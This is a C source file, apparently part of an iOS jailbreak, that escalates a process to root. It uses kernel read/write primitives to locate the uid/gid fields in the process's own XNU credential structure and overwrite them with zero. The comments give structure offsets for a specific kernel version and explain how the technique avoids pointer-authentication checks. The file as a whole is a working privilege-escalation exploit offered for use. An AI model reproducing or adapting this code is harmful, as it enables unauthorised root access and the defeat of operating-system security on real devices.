// jb_cred.c — root plan A: zero the uid/gid integer block of OUR OWN
// credential object, in place. PAC-safe by construction: only plain
// 4-byte integers are ever written — never a pointer, never a signed
// value, so no authentication can break and no address can die.
//
// LAYOUT (xnu-12377.41.6 bsd/sys/ucred.h, SOURCE-CERTAIN):
//   both #if BSD_KERNEL_PRIVATE branches (cr_rw+cr_unused vs LIST_ENTRY)
//   are 16 bytes, so cr_ref lands at +16 and cr_posix at +24 either way:
//     +16 cr_ref (u_long)              NEVER touched — refcount
//     +24 cr_uid  +28 cr_ruid  +32 cr_svuid        (501 for our app)
//     +36 cr_ngroups(u16)+pad          (1, not 501: not a candidate)
//     +40 cr_groups[NGROUPS]           groups[0] = 501 (mobile)
//     cr_rgid cr_svgid cr_gmuid cr_flags           (501/501/501/small)
//     ~+128 cr_label (kernel pointer)  excluded by the qword rule
//
// CANDIDATE RULE: dword == 501 inside [24,136) AND the OTHER half of
// its containing 8-byte qword is < 0x10000 (a small integer neighbor).
// A pointer half is always >= 0x10000, so label/ref halves can never
// qualify. Fewer than 4 candidates = layout surprise = REFUSE.
//
// VERIFY: userland getuid/geteuid/getgid/getegid must all read 0 —
// the syscall is the only authority on "am I root". Any doubt and every
// original dword is written back before returning.
#include <unistd.h>
#include <string.h>
#include "jb_proto.h"

#define A_LO        24u          // first scannable byte (cr_uid)
#define A_HI       136u          // past cr_flags, short of label ptr
#define A_MIN_CAND   4           // uid+ruid+svuid+groups[0] minimum
#define A_MAX_CAND  32           // bounded: more = layout surprise

int jb_root_cred(struct jb_ctx *c)
{
    if (!c || !c->cred) return -100;
    if (getuid() == 0) return 0;          // already root (re-run)

    uint8_t buf[A_HI - A_LO];
    if (raw_kread(c->cred + A_LO, buf, sizeof buf)) return -101;

    uint32_t offs[A_MAX_CAND], saved[A_MAX_CAND];
    int n = 0;
    for (uint32_t o = 0; o + 4 <= sizeof buf; o += 4) {
        uint32_t v;
        memcpy(&v, buf + o, 4);
        if (v != 501) continue;

        // other half of the containing qword must be a small integer
        uint32_t abs = A_LO + o;
        uint32_t qo  = abs & ~7u;
        uint32_t other;
        memcpy(&other, buf + (qo - A_LO) + ((abs == qo) ? 4 : 0), 4);
        if (other >= 0x10000u) continue;  // pointer half: not a uid

        if (n == A_MAX_CAND) return -102; // too many: refuse, log below
        offs[n]  = abs;
        saved[n] = v;
        n++;
    }
    if (n < A_MIN_CAND) {
        jb_log("credA: %d candidates (need %d) — layout mismatch",
               n, A_MIN_CAND);
        return -102;
    }
    jb_log("credA: %d uid/gid dwords to zero", n);

    // zero each dword; kwrite enforces read-back per write, and a
    // failure rolls back everything already changed before bailing
    uint32_t zero = 0;
    for (int i = 0; i < n; i++) {
        if (kwrite(c->cred + offs[i], &zero, 4)) {
            int rb = 0;
            for (int j = 0; j < i; j++)
                if (kwrite(c->cred + offs[j], &saved[j], 4)) rb++;
            jb_log("credA: write %d failed, rollback incomplete=%d",
                   i, rb);
            return -103;
        }
    }

    // userland verification — all four identities must read 0
    if (getuid() == 0 && geteuid() == 0 && getgid() == 0 &&
        getegid() == 0)
        return 0;

    // not root after all: every original byte goes back EXACTLY
    int bad = 0;
    for (int i = 0; i < n; i++)
        if (kwrite(c->cred + offs[i], &saved[i], 4)) bad++;
    if (bad) {
        jb_log("credA: CRITICAL %d restore writes failed", bad);
        return -104;
    }
    jb_log("credA: verify failed, %d dwords restored", n);
    return -105;
}
